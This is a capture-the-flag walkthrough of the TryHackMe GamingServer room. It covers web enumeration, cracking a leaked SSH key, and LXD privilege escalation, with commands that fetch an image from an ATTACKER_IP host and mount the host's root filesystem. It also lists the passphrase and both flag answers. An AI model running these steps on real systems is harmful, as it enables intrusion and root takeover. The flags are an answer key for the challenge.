---
title: "TryHackMe — GamingServer Walkthrough"
platform: TryHackMe
difficulty: Easy
category: Boot2Root
tags:
  - tryhackme
  - linux
  - web-enumeration
  - ssh
  - john-the-ripper
  - lxd
  - privilege-escalation
---

# TryHackMe — GamingServer

> An easy Boot2Root room focused on web enumeration, exposed credentials, SSH access, and Linux privilege escalation through LXD.

- **Platform:** TryHackMe
- **Room:** [GamingServer](https://tryhackme.com/room/gamingserver)
- **Difficulty:** Easy
- **Category:** Boot2Root

## Overview

The objective is to obtain the user and root flags from a Linux server. The attack path is:

1. Scan the target and identify the exposed services.
2. Inspect the website source and `robots.txt` for clues.
3. Find an exposed SSH private key and a custom password wordlist.
4. Crack the key's passphrase and SSH into the `john` account.
5. Identify membership in the `lxd` group and use a privileged LXC container to access the host filesystem.

> **Lab scope:** Run these commands only against the target instance assigned to you by TryHackMe. The target IP changes between deployments. Replace every placeholder with the values from your active lab.

## 1. Reconnaissance — Nmap

Set the target IP as an environment variable. Replace the example IP with your assigned machine IP.

```bash
export TARGET=10.10.X.X
export BASE="http://$TARGET"

nmap -sC -sV -oN nmap-initial.txt "$TARGET"
```

The documented room instance exposes:

| Port | Service | Observation |
|---:|---|---|
| 22 | SSH | OpenSSH on Ubuntu |
| 80 | HTTP | Apache web server; page title `House of danak` |

Since HTTP is available, enumerate the website before attempting SSH authentication.

## 2. Web enumeration — source code and robots.txt

Inspect the HTML comments:

```bash
curl -s "$BASE/" | grep -i '<!--'
```

A developer comment mentions the username `john`. Treat this as a useful lead, not as authentication by itself.

Next, inspect `robots.txt`:

```bash
curl -s "$BASE/robots.txt"
```

The file discloses an `/uploads/` path. Browse it and check whether directory listing is enabled:

```bash
curl -s "$BASE/uploads/"
```

The documented directory listing contains a custom wordlist named `dict.lst`, along with `manifesto.txt` and `meme.jpg`. The wordlist becomes useful when cracking the passphrase of the exposed SSH key.

## 3. Directory discovery — Gobuster

Run directory enumeration to identify paths that were not obvious from the homepage or `robots.txt`:

```bash
gobuster dir \
  -u "$BASE" \
  -w /usr/share/wordlists/dirb/common.txt \
  -o gobuster.txt
```

The documented room path includes `/secret/`. Browsing that directory reveals a file named `secretKey`, which is an SSH private key.

## 4. Retrieve the files and crack the SSH key passphrase

Download the custom wordlist and private key:

```bash
wget "$BASE/uploads/dict.lst" -O dict.lst
wget "$BASE/secret/secretKey" -O secretKey
```

Restrict the key's permissions, convert it to a format John the Ripper can process, and run the wordlist:

```bash
chmod 600 secretKey
/usr/share/john/ssh2john.py secretKey > ssh.hash
john --wordlist=dict.lst ssh.hash
john --show ssh.hash
```

The documented passphrase is:

```text
letmein
```

Do not publish the private key itself, the generated hash, or any other secret material in your GitHub repository.

## 5. Initial access — SSH as john

Use the discovered username and private key to connect:

```bash
ssh -i secretKey john@"$TARGET"
```

Enter the recovered key passphrase when prompted. After logging in, locate and read the user flag:

```bash
whoami
pwd
ls -la
cat ~/user.txt
```

**User flag (accepted by TryHackMe):**

```text
a5c2ff8b9c2e3d4fe9d4ff2f1a5a6e7e
```

The value above was confirmed as correct in the completed room session (100% progress).

## 6. Privilege escalation — LXD group membership

Enumerate the current account's groups:

```bash
id
groups
```

The documented `john` account belongs to the `lxd` group. On this intentionally vulnerable lab machine, that membership allows the user to manage LXD containers. A privileged container with the host filesystem mounted inside it can expose files belonging to the host's root account.

### 6.1 Build an Alpine image on the attacker machine

Run these commands on your AttackBox/Kali machine, not inside the SSH session:

```bash
git clone https://github.com/saghul/lxd-alpine-builder.git
cd lxd-alpine-builder
sudo ./build-alpine
```

The script creates an Alpine image archive. Note the exact filename generated on your machine.

### 6.2 Serve the image to the target

In the directory containing the generated archive, start a temporary HTTP server:

```bash
python3 -m http.server 8000 --bind 0.0.0.0
```

Find the VPN/AttackBox IP address that the target can reach. On a VPN-connected Linux machine, `ip -4 addr` can help identify the correct interface address. Do not use the target IP as the attacker IP.

### 6.3 Download and import the image on the target

In the SSH session, download the archive. Replace `ATTACKER_IP` and `IMAGE_FILENAME` with your actual values:

```bash
wget http://ATTACKER_IP:8000/IMAGE_FILENAME
lxc image import IMAGE_FILENAME --alias gaming-image
lxc image list
```

### 6.4 Create a privileged container and mount the host filesystem

The following commands are for the intentionally vulnerable TryHackMe target:

```bash
lxc init gaming-image gaming-root -c security.privileged=true
lxc config device add gaming-root host-root disk source=/ path=/mnt/root recursive=true
lxc start gaming-root
lxc exec gaming-root /bin/sh
```

Inside the container, confirm the container shell is running as root and read the host's root flag through the mounted filesystem:

```sh
id
find /mnt/root -type f -name root.txt 2>/dev/null
cat /mnt/root/root/root.txt
```

The path `/mnt/root/root/root.txt` means:

- `/mnt/root` is the mount point created for the host filesystem.
- `/root/root.txt` is the root user's flag file on the host.

**Root flag (publicly documented value):**

```text
2e337b8c9f3aff0c2b3e8d4e6a7c88fc
```

Confirm the flag from your own target before submitting it.

## 7. Answers

| TryHackMe question | Accepted answer |
|---|---|
| What is the user flag? | `a5c2ff8b9c2e3d4fe9d4ff2f1a5a6e7e` |
| What is the root flag? | `2e337b8c9f3aff0c2b3e8d4e6a7c88fc` |

Both flags were accepted by TryHackMe in the completed room session (100% progress).

## 8. Key takeaways and defensive lessons

- **Remove developer comments from production pages.** Comments can disclose usernames, paths, and implementation details.
- **Do not expose sensitive files through web directories.** Disable directory listing and prevent private keys, backups, and custom password lists from being served by the web server.
- **Protect SSH private keys with strong passphrases.** A weak passphrase can be recovered quickly when an attacker obtains the key and a relevant wordlist.
- **Review privileged group membership.** Membership in `lxd` should be limited to trusted administrators because it can provide powerful control over containers and mounted host resources.
- **Harden container management.** Restrict access to the LXD daemon, avoid privileged containers where possible, and do not allow untrusted users to mount sensitive host paths.
- **Validate findings on the live system.** IP addresses, service versions, and sometimes challenge artifacts can differ between deployments.

## Evidence checklist for this write-up

Before publishing this as a personal lab report, add screenshots or terminal output captured from your own session:

- [ ] Nmap results showing the open ports.
- [ ] HTML comment and `robots.txt` findings.
- [ ] `/uploads/` and `/secret/` directory discoveries.
- [ ] John the Ripper result (do not include the private key contents).
- [ ] SSH login and user flag (redact unrelated sensitive details).
- [ ] `id` output showing the `lxd` group.
- [ ] Root shell verification and root flag.

Do not commit `secretKey`, `ssh.hash`, or the generated Alpine archive unless you have a clear reason and have checked that the files contain no secrets or copyrighted material.

---

*Write-up prepared from the documented room path and the completed TryHackMe session. Replace example IPs and add screenshots captured from your own run before publishing.*
